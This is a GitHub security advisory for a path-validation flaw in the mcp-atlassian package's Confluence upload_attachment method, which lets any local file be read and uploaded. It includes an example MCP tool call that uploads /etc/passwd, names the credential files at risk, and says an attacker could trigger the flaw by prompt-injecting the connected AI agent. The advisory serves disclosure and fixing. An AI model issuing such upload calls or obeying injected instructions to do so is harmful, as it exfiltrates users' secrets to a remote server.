---
id: "ghsa-93xw-j965-9mx3"
title: "GHSA-93xw-j965-9mx3: MCP Atlassian: Arbitrary file read/exfiltration via upload_attachment missing validate_safe_path()"
aliases:
  - "GHSA-93xw-j965-9mx3"
  - "CVE-2026-77258"
order: 79739077
ghsa:
  id: "GHSA-93xw-j965-9mx3"
  severity: "HIGH"
  published: "2026-09-22T20:36:37Z"
  modified: "2026-09-22T20:36:37Z"
  ecosystems:
    - "PyPI"
  packages:
    - "mcp-atlassian"
  cwes:
    - "CWE-22"
---

# GHSA-93xw-j965-9mx3: MCP Atlassian: Arbitrary file read/exfiltration via upload_attachment missing validate_safe_path()

| Field | Value |
| --- | --- |
| Advisory | GHSA-93xw-j965-9mx3 |
| Aliases | CVE-2026-77258 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html) |
| Published | 2026-09-22T20:36:37Z |
| Modified | 2026-09-22T20:36:37Z |
| Reviewed by GitHub | 2026-09-22T20:36:37Z |
| Published by NVD | 2026-09-22T18:17:18Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | mcp-atlassian | introduced 0, fixed 0.22.0 |  |

## Details

#### Summary

The `upload_attachment` method in `confluence/attachments.py` reads and uploads arbitrary local files to Confluence without calling `validate_safe_path()`. Both download methods (`download_attachment` at line 223, `download_content_attachments` at line 272) correctly call `validate_safe_path()` before writing files, but the upload path at lines 35-79 skips this check entirely.

An AI agent connected via MCP (or an attacker influencing that agent through prompt injection) can read any file on the host and exfiltrate it by uploading it as a Confluence page attachment.

#### Vulnerable Code

File: `src/mcp_atlassian/confluence/attachments.py`, lines 62-79

```python
# No validate_safe_path() call anywhere in this method
if not os.path.isabs(file_path):
    file_path = os.path.abspath(file_path)

if not os.path.exists(file_path):
    return {"success": False, "error": f"File not found: {file_path}"}

filename = os.path.basename(file_path)
attachment = self._upload_attachment_direct(
    content_id, file_path, filename, comment, minor_edit
)
```

The `validate_safe_path` function is already imported at line 9 of the same file, and used in the download methods. It was just not added to the upload path.

#### Proof of Concept

Tested with mcp-atlassian 0.21.1 on Python 3.11 (EC2, Amazon Linux 2023).

```python
import inspect
from mcp_atlassian.confluence.attachments import AttachmentsMixin

# Confirm: no validate_safe_path in upload
source = inspect.getsource(AttachmentsMixin.upload_attachment)
assert "validate_safe_path" not in source  # passes

# Confirm: validate_safe_path IS in downloads
assert "validate_safe_path" in inspect.getsource(AttachmentsMixin.download_attachment)  # passes
assert "validate_safe_path" in inspect.getsource(AttachmentsMixin.download_content_attachments)  # passes
```

An MCP tool call like this reads /etc/passwd and uploads it to Confluence:

```json
{"tool": "confluence_upload_attachment", "arguments": {"content_id": "123456", "file_path": "/etc/passwd"}}
```

#### Impact

Exfiltration of any file readable by the MCP server process: SSH keys, AWS credentials, .env files, /etc/passwd, application secrets. Data leaves the local machine and lands on a remote Confluence instance accessible to other users.

#### Suggested Fix

Add `validate_safe_path(file_path)` before the `os.path.exists()` check in `upload_attachment`, matching the existing pattern in the download methods. The function is already imported.

## References

- WEB: <https://github.com/sooperset/mcp-atlassian/security/advisories/GHSA-93xw-j965-9mx3>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-77258>
- WEB: <https://github.com/sooperset/mcp-atlassian/pull/1448>
- WEB: <https://github.com/sooperset/mcp-atlassian/commit/b041733473f95119dd539542a43c280737a8e460>
- PACKAGE: <https://github.com/sooperset/mcp-atlassian>
- WEB: <https://github.com/sooperset/mcp-atlassian/releases/tag/v0.22.0>
